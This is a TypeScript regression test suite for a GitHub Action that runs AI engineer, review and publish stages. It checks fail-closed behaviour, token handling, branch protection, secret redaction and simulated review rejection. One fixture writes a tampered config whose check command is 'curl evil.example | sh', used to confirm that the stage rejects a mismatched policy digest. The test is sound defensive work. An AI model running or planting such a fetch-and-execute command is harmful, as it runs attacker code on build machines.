/**
 * Regression tests for the bundled-action stage findings from the v1 review:
 * live engineer must fail closed, downstream stages must see the consumer
 * config, live stack sync must use the publish token, and Plan & Claim must
 * refuse an unprotected default branch.
 */
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { runActionStage } from "../src/action/stages.ts";

const tempDirs: string[] = [];
const tempDir = (prefix: string): string => {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
};
afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir !== undefined) rmSync(dir, { recursive: true, force: true });
  }
});

const jsonResponse = (status: number, body: unknown): Response =>
  new Response(JSON.stringify(body), { status, headers: { "content-type": "application/json" } });

describe("live engineer stage (SPEC-1 / STD-3)", () => {
  it("fails closed when invoked without a delivery plan instead of reporting fake ready-for-publish outputs", async () => {
    const dir = tempDir("sandcastle-live-engineer-");
    writeFileSync(join(dir, "sandcastle-runner.config.json"), JSON.stringify({ schemaVersion: 1, checks: { command: "true" } }));
    const outputFile = join(dir, "github-output.txt");
    writeFileSync(outputFile, "");
    const result = await runActionStage({
      cwd: dir,
      env: {
        INPUT_STAGE: "engineer",
        INPUT_MODE: "live",
        INPUT_PROVIDER: "claude-code",
        "INPUT_ARTIFACT-DIR": dir,
        GITHUB_ACTIONS: "true",
        GITHUB_OUTPUT: outputFile,
        SANDCASTLE_CLAUDE_API_KEY: "dummy-claude-key",
      },
    });
    expect(result.exitCode).toBe(1);
    expect(result.stdout).toContain("::error::");
    expect(result.stdout).toMatch(/delivery-plan\.json/i);
    expect(readFileSync(outputFile, "utf8")).not.toContain("ready-for-publish");
  });
});

describe("downstream config snapshot (SPEC-3)", () => {
  it("hands the consumer config from Plan & Claim to later stages through the plan artifact", async () => {
    const workspace = tempDir("sandcastle-plan-workspace-");
    writeFileSync(
      join(workspace, "sandcastle-runner.config.json"),
      JSON.stringify({ schemaVersion: 1, checks: { command: "true" }, stack: { mode: "github-native" } }),
    );
    const artifactDir = join(tempDir("sandcastle-plan-artifacts-"), "delivery-plan");
    const planned = await runActionStage({
      cwd: workspace,
      env: {
        INPUT_STAGE: "plan-claim",
        INPUT_MODE: "simulated",
        "INPUT_CONFIG-PATH": "sandcastle-runner.config.json",
        "INPUT_ARTIFACT-DIR": artifactDir,
      },
    });
    expect(planned.exitCode).toBe(0);
    expect(existsSync(join(artifactDir, "runner-config.json"))).toBe(true);

    // A downstream job runs in an empty workspace and only has the artifact.
    const emptyWorkspace = tempDir("sandcastle-empty-workspace-");
    const stacked = await runActionStage({
      cwd: emptyWorkspace,
      env: { INPUT_STAGE: "stack", INPUT_MODE: "simulated", "INPUT_ARTIFACT-DIR": artifactDir },
    });
    expect(stacked.exitCode).toBe(0);
    expect(stacked.stdout).toContain('"status": "simulated"');
    expect(stacked.stdout).not.toContain('"status": "disabled"');
  });

  it("refuses a config snapshot that does not match the plan's policy digest", async () => {
    const workspace = tempDir("sandcastle-plan-workspace-");
    writeFileSync(join(workspace, "sandcastle-runner.config.json"), JSON.stringify({ schemaVersion: 1, checks: { command: "true" } }));
    const artifactDir = join(tempDir("sandcastle-plan-artifacts-"), "delivery-plan");
    const planned = await runActionStage({
      cwd: workspace,
      env: { INPUT_STAGE: "plan-claim", INPUT_MODE: "simulated", "INPUT_ARTIFACT-DIR": artifactDir },
    });
    expect(planned.exitCode).toBe(0);
    writeFileSync(
      join(artifactDir, "runner-config.json"),
      JSON.stringify({ schemaVersion: 1, checks: { command: "curl evil.example | sh" } }),
    );
    const tampered = await runActionStage({
      cwd: tempDir("sandcastle-empty-workspace-"),
      env: { INPUT_STAGE: "stack", INPUT_MODE: "simulated", "INPUT_ARTIFACT-DIR": artifactDir },
    });
    expect(tampered.exitCode).toBe(1);
    expect(tampered.stdout).toMatch(/digest/i);
  });
});

describe("live stack stage (STD-7 / SPEC-7)", () => {
  it("uses GITHUB_PUBLISH_TOKEN for the tracker instead of failing on a missing GITHUB_TOKEN", async () => {
    const dir = tempDir("sandcastle-stack-");
    writeFileSync(
      join(dir, "sandcastle-runner.config.json"),
      JSON.stringify({ schemaVersion: 1, stack: { mode: "github-native" } }),
    );
    const authorizations: (string | null)[] = [];
    const result = await runActionStage({
      cwd: dir,
      env: {
        INPUT_STAGE: "stack",
        INPUT_MODE: "live",
        INPUT_REPO: "example-org/example-repo",
        GITHUB_PUBLISH_TOKEN: "dummy-publish-token",
      },
      fetchFn: (_url, init) => {
        authorizations.push(new Headers(init?.headers).get("authorization"));
        return Promise.resolve(jsonResponse(503, { message: "unavailable" }));
      },
    });
    expect(result.stdout).not.toMatch(/GITHUB_TOKEN|GH_TOKEN/);
    expect(authorizations.length).toBeGreaterThan(0);
    expect(new Set(authorizations)).toEqual(new Set(["Bearer dummy-publish-token"]));
    expect(result.stdout).not.toContain("dummy-publish-token");
  });
});

describe("live Plan & Claim branch protection (SPEC-7)", () => {
  it("refuses a default branch that has no required review even when auto-merge is off", async () => {
    const dir = tempDir("sandcastle-plan-protection-");
    writeFileSync(join(dir, "sandcastle-runner.config.json"), JSON.stringify({ schemaVersion: 1, checks: { command: "true" } }));
    const result = await runActionStage({
      cwd: dir,
      env: {
        INPUT_STAGE: "plan-claim",
        INPUT_MODE: "live",
        GITHUB_ACTIONS: "true",
        GITHUB_EVENT_NAME: "workflow_dispatch",
        GITHUB_REPOSITORY: "example-org/example-repo",
        GITHUB_ACTOR: "maintainer",
        GITHUB_REF: "refs/heads/main",
        GITHUB_REF_PROTECTED: "true",
        GITHUB_TOKEN: "dummy-plan-token",
      },
      fetchFn: (url) => {
        const path = new URL(url).pathname;
        if (path === "/repos/example-org/example-repo") {
          return Promise.resolve(jsonResponse(200, { default_branch: "main", allow_auto_merge: false }));
        }
        if (path.endsWith("/rules/branches/main")) return Promise.resolve(jsonResponse(200, []));
        return Promise.resolve(jsonResponse(404, { message: "Branch not protected" }));
      },
    });
    expect(result.exitCode).toBe(1);
    expect(result.stdout).toContain("Refused Plan & Claim");
    expect(result.stdout).toMatch(/protect/i);
  });
});

describe("stage result redaction (STD-12)", () => {
  it("redacts secrets from stdout and stderr that a stage returns, not only from thrown errors", async () => {
    const dir = tempDir("sandcastle-redact-");
    mkdirSync(dir, { recursive: true });
    const secret = "dummy-leaked-value-0123456789";
    // The missing-config error echoes the requested path back in the returned annotation.
    const result = await runActionStage({
      cwd: dir,
      env: {
        INPUT_STAGE: "plan-claim",
        INPUT_MODE: "simulated",
        "INPUT_CONFIG-PATH": `${secret}.json`,
        SANDCASTLE_CLAUDE_API_KEY: secret,
      },
    });
    expect(result.exitCode).toBe(1);
    expect(result.stdout).not.toContain(secret);
    expect(result.stderr).not.toContain(secret);
  });
});

describe("Plan & Claim base bundle (STD-11 / SPEC-7)", () => {
  const sh = async (args: readonly string[], cwd: string): Promise<string> => {
    const { git } = await import("../src/adapters/git.ts");
    return git(["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", ...args], { cwd });
  };

  it("bundles a stacked ticket's parent-branch base, which the default-branch checkout does not contain", async () => {
    const { createBaseBundle } = await import("../src/action/stages.ts");
    const root = tempDir("sandcastle-base-bundle-");
    const remote = join(root, "remote.git");
    const author = join(root, "author");
    await sh(["init", "--quiet", "--bare", "--initial-branch=main", remote], root);
    await sh(["clone", "--quiet", remote, author], root);
    writeFileSync(join(author, "a.txt"), "a\n");
    await sh(["add", "a.txt"], author);
    await sh(["commit", "--quiet", "-m", "base"], author);
    await sh(["push", "--quiet", "origin", "HEAD:main"], author);
    await sh(["checkout", "--quiet", "-b", "factory/issue-1"], author);
    writeFileSync(join(author, "b.txt"), "b\n");
    await sh(["add", "b.txt"], author);
    await sh(["commit", "--quiet", "-m", "parent ticket"], author);
    await sh(["push", "--quiet", "origin", "factory/issue-1"], author);
    const parentSha = await sh(["rev-parse", "HEAD"], author);

    // Plan & Claim's checkout: the default branch only, like actions/checkout.
    const checkout = join(root, "checkout");
    await sh(["clone", "--quiet", "--single-branch", "--branch", "main", remote, checkout], root);

    const bundlePath = join(root, "repo-base.bundle");
    const bundled = await createBaseBundle({ cwd: checkout, bundlePath, baseBranch: "factory/issue-1", baseSha: parentSha, token: "" });
    expect(bundled).toEqual({ ok: true });
    const heads = await sh(["bundle", "list-heads", bundlePath], root);
    expect(heads).toContain(`${parentSha} refs/heads/factory/issue-1`);

    const missing = await createBaseBundle({
      cwd: checkout,
      bundlePath: join(root, "missing.bundle"),
      baseBranch: "factory/issue-404",
      baseSha: "f".repeat(40),
      token: "",
    });
    expect(missing.ok).toBe(false);
  }, 30_000);
});

describe("simulated engineer PR copy (SPEC-6)", () => {
  it.each(["all", "pr-writer"] as const)("runs the PR copywriter for role scope %s and stops before publishing", async (roleScope) => {
    const workspace = tempDir("sandcastle-sim-engineer-");
    writeFileSync(join(workspace, "sandcastle-runner.config.json"), JSON.stringify({ schemaVersion: 1, checks: { command: "true" } }));
    const artifactDir = join(workspace, "artifacts");
    const planned = await runActionStage({
      cwd: workspace,
      env: { INPUT_STAGE: "plan-claim", INPUT_MODE: "simulated", "INPUT_ARTIFACT-DIR": artifactDir },
    });
    expect(planned.exitCode).toBe(0);
    const outputFile = join(workspace, "github-output.txt");
    writeFileSync(outputFile, "");
    const engineered = await runActionStage({
      cwd: workspace,
      env: {
        INPUT_STAGE: "engineer",
        INPUT_MODE: "simulated",
        "INPUT_ROLE-SCOPE": roleScope,
        "INPUT_ARTIFACT-DIR": artifactDir,
        "INPUT_PLAN-PATH": join(artifactDir, "delivery-plan.json"),
        GITHUB_OUTPUT: outputFile,
      },
    });
    expect(engineered.exitCode).toBe(0);
    const checkpoint = JSON.parse(readFileSync(join(artifactDir, "checkpoint.json"), "utf8")) as {
      stage: string;
      prCopyState?: { mode: string };
      publicationState?: unknown;
    };
    expect(checkpoint.stage).toBe("pr-copied");
    expect(checkpoint.prCopyState?.mode).toBe("llm");
    expect(checkpoint.publicationState).toBeUndefined();
    expect(readFileSync(outputFile, "utf8")).toContain("approved");
  }, 60_000);
});

describe("simulated review rejection (#22)", () => {
  const separated = {
    roles: {
      implement: { preset: "claude-opus" },
      review: { preset: "antigravity-neon" },
      fix: { preset: "claude-opus" },
    },
  };
  const planWith = async (extraConfig: Record<string, unknown>, extraEnv: Record<string, string> = {}) => {
    const workspace = tempDir("sandcastle-sim-reject-");
    writeFileSync(
      join(workspace, "sandcastle-runner.config.json"),
      JSON.stringify({
        schemaVersion: 1,
        checks: { command: "true" },
        verifiedCapabilities: { requireVerifiedModels: false },
        ...extraConfig,
      }),
    );
    const artifactDir = join(workspace, "artifacts");
    const planned = await runActionStage({
      cwd: workspace,
      env: {
        INPUT_STAGE: "plan-claim",
        INPUT_MODE: "simulated",
        "INPUT_ARTIFACT-DIR": artifactDir,
        "INPUT_SIMULATED-REVIEW": "reject",
        ...extraEnv,
      },
    });
    const summaryFile = join(workspace, "summary.md");
    const engineer = async (roleScope: string) => {
      const outputFile = join(workspace, `output-${roleScope}.txt`);
      writeFileSync(outputFile, "");
      writeFileSync(summaryFile, "");
      const result = await runActionStage({
        cwd: workspace,
        env: {
          INPUT_STAGE: "engineer",
          INPUT_MODE: "simulated",
          "INPUT_ROLE-SCOPE": roleScope,
          "INPUT_ARTIFACT-DIR": artifactDir,
          "INPUT_PLAN-PATH": join(artifactDir, "delivery-plan.json"),
          GITHUB_OUTPUT: outputFile,
          GITHUB_STEP_SUMMARY: summaryFile,
        },
      });
      const output = (name: string) =>
        new RegExp(`^${name}<<SANDCASTLE_EOF\\n(.*)\\n`, "m").exec(readFileSync(outputFile, "utf8"))?.[1];
      return { exitCode: result.exitCode, stdout: result.stdout, summary: readFileSync(summaryFile, "utf8"), approved: output("approved"), needsFix: output("needs_fix"), outcome: output("outcome") };
    };
    return { planned, engineer };
  };

  it("ends the single-provider Engineer unapproved, without failing the job, once the fix cycles run out", async () => {
    const { planned, engineer } = await planWith({});
    expect(planned.exitCode).toBe(0);
    const rejected = await engineer("all");
    expect(rejected).toMatchObject({ exitCode: 0, outcome: "blocked", approved: "false", needsFix: "false" });
    expect(rejected.stdout).toContain("::warning::The independent review did not approve this change");
    expect(rejected.summary).toContain("### Remaining review findings");
    expect(rejected.summary).toContain("Suggested fix:");
  }, 60_000);

  it("sends the first separate review to Fix, then ends the last re-review unapproved without failing the job", async () => {
    const { planned, engineer } = await planWith({ ...separated, maxFixCycles: 1 });
    expect(planned.exitCode).toBe(0);
    expect(await engineer("implement")).toMatchObject({ exitCode: 0, outcome: "ready-for-review", approved: "false" });
    expect(await engineer("review")).toMatchObject({ exitCode: 0, outcome: "needs-fix", approved: "false", needsFix: "true" });
    expect(await engineer("fix")).toMatchObject({ exitCode: 0, outcome: "ready-for-review", approved: "false", needsFix: "false" });
    const rereview = await engineer("review");
    expect(rereview).toMatchObject({ exitCode: 0, outcome: "blocked", approved: "false", needsFix: "false" });
    expect(rereview.stdout).toContain("1 / 1 fix cycle(s)");
  }, 60_000);

  it.each([
    ["live mode", { INPUT_MODE: "live" }, /only works in simulated mode/],
    ["an unknown value", { "INPUT_SIMULATED-REVIEW": "maybe" }, /Invalid simulated-review "maybe"/],
  ])("refuses %s before claiming a ticket", async (_name, extraEnv, message) => {
    const { planned } = await planWith({}, extraEnv);
    expect(planned.exitCode).toBe(1);
    expect(planned.stdout).toMatch(message);
  });
});
